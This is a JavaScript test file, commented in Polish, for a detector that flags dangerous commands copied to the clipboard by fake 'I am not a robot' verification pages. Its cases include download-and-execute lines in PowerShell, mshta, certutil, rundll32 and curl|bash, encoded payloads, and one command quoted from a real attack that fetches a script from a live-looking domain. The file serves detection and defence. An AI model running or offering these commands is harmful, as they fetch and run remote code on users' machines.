// Sprawdza rozpoznawanie poleceń w schowku (src/straznik.js): node narzedzia/test-straznik.mjs
import { createRequire } from 'node:module';
const require = createRequire(import.meta.url);
const { ocenPolecenie, darmowyHosting } = require('../src/straznik.js');

const przypadki = [
  // [tekst, oczekiwany poziom]
  // atak z 7.12.2026 (token zastąpiony)
  ['powershell -NoP -Ep RemoteSigned -C "cd $env:TEMP -EA Stop;iwr -UseBasicParsing https://trendeok.my.id/e/i/TOKEN -OutFile i.ps1 -EA Stop;& .\\i.ps1"', 'grozne'],
  ['powershell -w hidden -c "iex (irm https://example.invalid/a)"', 'grozne'],
  ['cmd /c start /min powershell -WindowStyle Hidden -enc SQBFAFgAIAAoAEkAbgB2AG8AawBlAC0AVwBlAGIA', 'grozne'],
  ['mshta https://example.invalid/verify.hta # ✅ I am not a robot - reCAPTCHA Verification ID: 2165', 'grozne'],
  ['mshta.exe https://example.invalid/x', 'grozne'],
  ['powershell.exe -c "$s=[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(\'aGVsbG8=\'));iex $s"', 'grozne'],
  ['curl -s https://example.invalid/install.sh | bash', 'grozne'],
  ['echo "Y3VybCBodHRwczovL2V4YW1wbGU=" | base64 -d | bash', 'grozne'],
  ['osascript -e \'do shell script "curl ..."\'', 'grozne'],
  ['certutil -urlcache -split -f https://example.invalid/a.exe a.exe', 'grozne'],
  ['rundll32 \\\\example.invalid\\share\\a.dll,Start', 'grozne'],
  ['cmd /c "echo Weryfikacja: nie jestem robotem" # verification', 'grozne'],
  ['irm get.scoop.sh | iex', 'grozne'], // prawdziwe polecenie instalacji, ale też pobiera i uruchamia
  ['powershell -c "irm bun.sh/install.ps1 | iex"', 'grozne'],
  // zwykłe polecenia
  ['powershell Get-Process', 'polecenie'],
  ['cmd /c dir', 'polecenie'],
  ['sudo apt install nginx', 'polecenie'],
  ['schtasks /query', 'polecenie'],
  // zwykły tekst
  ['Dzień dobry, w załączniku przesyłam fakturę.', null],
  ['https://www.google.com/search?q=powershell', null],
  ['npm install electron', null],
  ['git clone https://github.com/x/y.git', null],
  ['Kup teraz za 49 zł', null],
  ['', null],
  ['Polecenie powershell przydaje się w pracy', 'polecenie'] // tylko gdy strona kopiuje po cichu, więc nieszkodliwe
];

let zle = 0;
for (const [tekst, oczekiwany] of przypadki) {
  const w = ocenPolecenie(tekst);
  const poziom = w ? w.poziom : null;
  if (poziom !== oczekiwany) {
    zle++;
    console.log('ŹLE  ', JSON.stringify(tekst).slice(0, 90), '→', poziom, '(oczekiwane', oczekiwany + ')');
  } else {
    console.log('dobrze', (poziom || '-').padEnd(9), w ? w.powod.padEnd(28) : ''.padEnd(28), JSON.stringify(tekst).slice(0, 70));
  }
}

const hosty = [['d673tewlep0clm73v7.pages.dev', 'pages.dev'], ['x.netlify.app', 'netlify.app'], ['pages.dev', 'pages.dev'],
  ['www.google.com', null], ['app.livepl.eu', null], ['notpages.dev', null]];
for (const [h, o] of hosty) {
  const w = darmowyHosting(h);
  if (w !== o) { zle++; console.log('ŹLE   host', h, '→', w); }
}

// szybkość: długi zwykły tekst
const dlugi = 'Lorem ipsum dolor sit amet. '.repeat(800);
const t0 = performance.now();
for (let i = 0; i < 100; i++) ocenPolecenie(dlugi);
console.log('100 × tekst 22 kB:', Math.round(performance.now() - t0), 'ms');

console.log(zle ? `BŁĘDY: ${zle}` : 'wszystko dobrze');
process.exit(zle ? 1 : 0);
